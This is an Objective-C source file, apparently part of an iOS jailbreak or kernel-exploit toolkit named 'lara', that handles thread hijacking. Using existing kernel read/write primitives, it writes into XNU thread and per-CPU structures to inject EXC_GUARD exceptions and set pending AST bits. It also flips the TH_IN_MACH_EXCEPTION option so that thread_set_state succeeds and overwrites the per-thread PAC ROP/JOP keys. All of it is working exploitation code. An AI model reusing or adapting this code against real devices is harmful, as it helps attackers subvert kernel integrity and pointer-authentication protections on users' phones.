#include "../LaraKRW_prefix.h"
//
//  thread.m
//  lara
//
//  Ported from kernel-exploit helper
//  Original by seo on 4/4/26.
//

#import "lk_thread.h"

#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import "../krw_bridge.h"
#import "../lk_utils.h"
#import "../lk_offsets.h"
#include "../offsets_profile.h"

// xnu-10002.81.5/osfmk/kern/ast.h
#define AST_GUARD               0x1000

// xnu-10002.81.5/osfmk/kern/thread.h
#define TH_IN_MACH_EXCEPTION    0x8000

// xnu-11417.140.69/bsd/sys/reason.h
#define OS_REASON_GUARD         23

// 27.0 thread machine fields (validated in slopius/80_remotecall_offsets.md)
static inline uint32_t thread_machine_cpudatap_off(void) {
    if (gProfileExtra.remote_call_valid && gProfileExtra.rc_thread_machine_CpuDatap) return gProfileExtra.rc_thread_machine_CpuDatap;
    return gProfileExtra.thread_machine_cpudatap ? gProfileExtra.thread_machine_cpudatap : 0x1b8U;
}
#define THREAD_MACHINE_CPUDATAP_OFF     thread_machine_cpudatap_off()
#define CPU_ACTIVE_THREAD_OFF           0x30
#define CPU_PENDING_AST_OFF             0x4c

bool thread_propagate_guard_ast(uint64_t thread) {
    uint64_t cpu = ds_kread64(thread + THREAD_MACHINE_CPUDATAP_OFF);
    if (!ds_isvalid(cpu)) return false;
    uint64_t active = ds_kread64(cpu + CPU_ACTIVE_THREAD_OFF);
    if (active != thread) return false;
    uint32_t pending = ds_kread32(cpu + CPU_PENDING_AST_OFF);
    pending |= AST_GUARD;
    ds_kwrite32(cpu + CPU_PENDING_AST_OFF, pending);
    return (ds_kread32(cpu + CPU_PENDING_AST_OFF) & AST_GUARD) != 0;
}

static void thread_clear_guard_ast_from_cpu(uint64_t thread) {
    uint64_t cpu = ds_kread64(thread + THREAD_MACHINE_CPUDATAP_OFF);
    if (!ds_isvalid(cpu)) return;
    if (ds_kread64(cpu + CPU_ACTIVE_THREAD_OFF) != thread) return;
    uint32_t pending = ds_kread32(cpu + CPU_PENDING_AST_OFF);
    if (pending & AST_GUARD) {
        ds_kwrite32(cpu + CPU_PENDING_AST_OFF, pending & ~((uint32_t)AST_GUARD));
    }
}

bool injectguardexc(uint64_t thread, uint64_t code) {
    if (!thread_get_t_tro(thread)) {
        printf("(thread) invalid tro, skipping exception injection as thread is dead\n");
        return false;
    }
    
    if(SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"18.4")) {
        ds_kwrite32(thread + off_thread_mach_exc_info_os_reason, OS_REASON_GUARD);
        ds_kwrite32(thread + off_thread_mach_exc_info_exception_type, 0);
        ds_kwrite64(thread + off_thread_mach_exc_info_code, code);
        ds_kwrite64(thread + off_thread_mach_exc_info_code + 8, 0);
    } else {
        ds_kwrite64(thread + off_thread_guard_exc_info_code, code);
    }
    
    uint32_t ast = ds_kread32(thread + off_thread_ast);
    ast |= AST_GUARD;
    ds_kwrite32(thread + off_thread_ast, ast);
    if ((ds_kread32(thread + off_thread_ast) & AST_GUARD) == 0) {
        printf("(thread) failed to set AST_GUARD on thread=0x%llx\n", (unsigned long long)thread);
        return false;
    }
    bool propagated = thread_propagate_guard_ast(thread);
    printf("(thread) injectguardexc thread=0x%llx ast=0x%x cpu_pending=%d\n",
           (unsigned long long)thread, ast, propagated ? 1 : 0);
    fflush(stdout);
    return true;
}

void clearguardexc(uint64_t thread) {
    if (!thread_get_t_tro(thread)) {
        printf("(thread) invalid tro, still clearing to avoid crash\n");
    }

    uint32_t ast = ds_kread32(thread + off_thread_ast);
    ast &= ~((uint32_t)AST_GUARD);
    ds_kwrite32(thread + off_thread_ast, ast);
    thread_clear_guard_ast_from_cpu(thread);
    
    if(SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"18.4")) {
        // Terminus-style guard injection writes exception_type=EXC_GUARD(12);
        // clear whenever os_reason is OS_REASON_GUARD (type is ignored for guard).
        if(ds_kread32(thread + off_thread_mach_exc_info_os_reason) == OS_REASON_GUARD) {
            ds_kwrite32(thread + off_thread_mach_exc_info_os_reason, 0);
            ds_kwrite32(thread + off_thread_mach_exc_info_exception_type, 0);
            ds_kwrite64(thread + off_thread_mach_exc_info_code, 0);
            ds_kwrite64(thread + off_thread_mach_exc_info_code + 8, 0);
        }
    } else {
        ds_kwrite64(thread + off_thread_guard_exc_info_code, 0);
    }
}

bool threadgetstate(mach_port_t machthread, arm_thread_state64_internal *outstate) {
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machthread, ARM_THREAD_STATE64, (thread_state_t)outstate, &count);
    
    if (kr != KERN_SUCCESS) {
        printf("(thread) unable to read thread state: 0x%x (%s)\n", kr, mach_error_string(kr));
        return false;
    }
    
    return true;
}

bool threadsetstate(mach_port_t machthread, uint64_t threadaddr, arm_thread_state64_internal *state) {
    uint16_t options = 0;
    if (threadaddr) {
        options = thread_get_options(threadaddr);
        options |= TH_IN_MACH_EXCEPTION;
        thread_set_options(threadaddr, options);
    }

    kern_return_t kr = thread_set_state(machthread, ARM_THREAD_STATE64, (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        printf("(thread) Failed thread_set_state: 0x%x (%s)\n", kr, mach_error_string(kr));
        return false;
    }

    if (threadaddr) {
        options &= ~TH_IN_MACH_EXCEPTION;
        thread_set_options(threadaddr, options);
    }
    
    return true;
}

bool threadresume(mach_port_t machthread) {
    kern_return_t kr = thread_resume(machthread);
    
    if (kr != KERN_SUCCESS) {
        printf("(thread) Unable to resume thread: 0x%x (%s)\n", kr, mach_error_string(kr));
        return false;
    }
    
    return true;
}

void threadsetpac(uint64_t threadaddr, uint64_t keya, uint64_t keyb) {
    ds_kwrite64(threadaddr + off_thread_machine_rop_pid, keya);
    ds_kwrite64(threadaddr + off_thread_machine_jop_pid, keyb);
}
